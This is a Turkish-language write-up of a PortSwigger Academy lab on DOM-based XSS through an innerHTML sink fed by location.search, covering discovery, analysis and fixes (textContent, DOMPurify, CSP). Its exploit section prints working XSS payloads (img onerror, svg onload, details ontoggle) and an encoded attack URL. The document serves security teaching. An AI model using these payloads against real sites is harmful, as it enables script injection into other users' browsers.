---
title: "DOM XSS in innerHTML sink using source location.search"
short_title: "DOM XSS · innerHTML"
slug: dom-xss-innerhtml
order: 6
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, dom-xss, innerhtml, owasp-a03]
description: "Arama sonuç mesajı innerHTML ile DOM'a yazılıyor; script etiketleri çalışmasa da olay yöneticisi taşıyan bir img etiketi ile kod çalıştırılabiliyor."
tldr:
  vuln: "`search` parametresinde DOM-based XSS (`innerHTML` sink, `location.search` source)"
  impact: "Kurbanın tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "Kullanıcı girdisi kodlama yapılmadan `innerHTML` özelliğine atanıyor"
  fix: "`textContent` kullanmak veya güvenilmeyen girdiyi DOMPurify gibi bir kütüphane ile sanitize etmek"
---

## Senaryo

Blog uygulamasının arama işlevi, aranan terimi sonuç sayfasında bir `<span>` elementi içinde gösteriyor. Değer `innerHTML` ile DOM'a yazılıyor. Hedef, `alert` fonksiyonunu çağıran bir DOM XSS saldırısı gerçekleştirmek.

## Keşif

Arama kutusuna `merhaba` yazıldığında URL şu hale geliyor:

```http
GET /?search=merhaba HTTP/2
Host: <lab-id>.web-security-academy.net
```

Sayfa kaynağında (Ctrl+U) ilgili HTML ve JavaScript bloğu:

```html
<h1><span>0 search results for '</span><span id="searchMessage"></span><span>'</span></h1>
<script>
    function doSearchQuery(query) {
        document.getElementById('searchMessage').innerHTML = query;
    }
    var query = (new URLSearchParams(window.location.search)).get('search');
    if(query) {
        doSearchQuery(query);
    }
</script>
```

## Analiz

Kod akışı:

1. URL'den `search` parametresi okunuyor (**source**: `location.search`).
2. `doSearchQuery` fonksiyonu `id="searchMessage"` olan `<span>` elementini buluyor.
3. Bu elementin `innerHTML` özelliğine girdi doğrudan atanıyor (**sink**: `innerHTML`).

Kaynak kodda `<span id="searchMessage"></span>` boş. Sayfa yüklendikten sonra JavaScript bu span'ın içeriğini dolduruyor. `merhaba` araması yapıldığında:

- **Ctrl+U** (sayfa kaynağı): `<span id="searchMessage"></span>` — boş.
- **F12 → Elements**: `<span id="searchMessage">merhaba</span>` — JS tarafından doldurulmuş.

Bu fark, verinin sunucu tarafından değil istemci tarafındaki JavaScript tarafından yazıldığını doğruluyor: DOM XSS.

`innerHTML` ile `document.write` arasında kritik bir fark var: `innerHTML` ile eklenen `<script>` etiketleri HTML5 spesifikasyonuna göre tarayıcı tarafından **çalıştırılmaz**. Dolayısıyla önceki lab'daki `<script>alert(1)</script>` burada işe yaramaz.

Ancak `innerHTML`, olay yöneticisi (event handler) taşıyan etiketleri oluşturur ve bu yöneticiler tetiklendiğinde JavaScript çalıştırılır.

## İstismar

`<img>` etiketi `src` özniteliğinde geçersiz bir değer aldığında `onerror` olayını tetikler:

```html
<img src=x onerror=alert(1)>
```

Bu payload `search` parametresine verildiğinde `innerHTML` atama sonucu DOM'da şu oluşur:

```html
<span id="searchMessage"><img src=x onerror=alert(1)></span>
```

Tarayıcı `<img>` elementini oluşturur, `x` adlı kaynağı yüklemeye çalışır, başarısız olur ve `onerror` yöneticisini çalıştırır. `alert(1)` penceresi açılır.

Saldırı URL'i:

```text
https://<lab-id>.web-security-academy.net/?search=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
```

Girdi doğrudan element içeriğine düştüğü için herhangi bir öznitelik veya etiket bağlamından çıkmaya gerek yoktur.

> **İPUCU** `innerHTML` sink'inde kullanılabilecek diğer etiketler: `<svg onload=alert(1)>`, `<body onload=alert(1)>`, `<details open ontoggle=alert(1)>`. Farklı tarayıcı ve bağlamlarda alternatifler işe yarayabilir.
{: .tip }

## Kök neden

Kullanıcı girdisi herhangi bir sanitizasyon veya kodlama uygulanmadan `innerHTML`'e atanıyor:

```javascript
document.getElementById('searchMessage').innerHTML = query;
```

`innerHTML` atanan değeri HTML olarak ayrıştırır. Girdi HTML açısından anlamlı karakterler içerdiğinde bunlar yapısal HTML olarak yorumlanır.

## Düzeltme

Yalnızca metin gösterilecekse `innerHTML` yerine `textContent` kullanılmalı:

```javascript
document.getElementById('searchMessage').textContent = query;
```

`textContent` değeri düz metin olarak yazar; HTML etiketleri oluşturulmaz. `<img src=x onerror=alert(1)>` sayfada aynen metin olarak görüntülenir.

HTML içeriğin gösterilmesi gerçekten gerekiyorsa girdi önce DOMPurify gibi bir sanitizasyon kütüphanesinden geçirilmeli:

```javascript
document.getElementById('searchMessage').innerHTML = DOMPurify.sanitize(query);
```

Ek savunma:

- Olay yöneticisi içeren etiketleri engelleyen bir **CSP** politikası ek koruma sağlar.
- Kullanıcı girdisinin DOM'a yazıldığı her nokta kod incelemesinde `innerHTML`, `outerHTML` ve `insertAdjacentHTML` aramasıyla tespit edilebilir.

## Çıkarımlar

- Sink türü payload seçimini belirler: `document.write` → `<script>` çalışır; `innerHTML` → yalnızca olay yöneticileri çalışır.
- `innerHTML` kullanımı `document.write` kadar yaygın ve neredeyse aynı derecede tehlikelidir.
- `textContent` ile `innerHTML` arasındaki farkı bilmek, hem saldırı hem savunma açısından temel bir bilgidir.
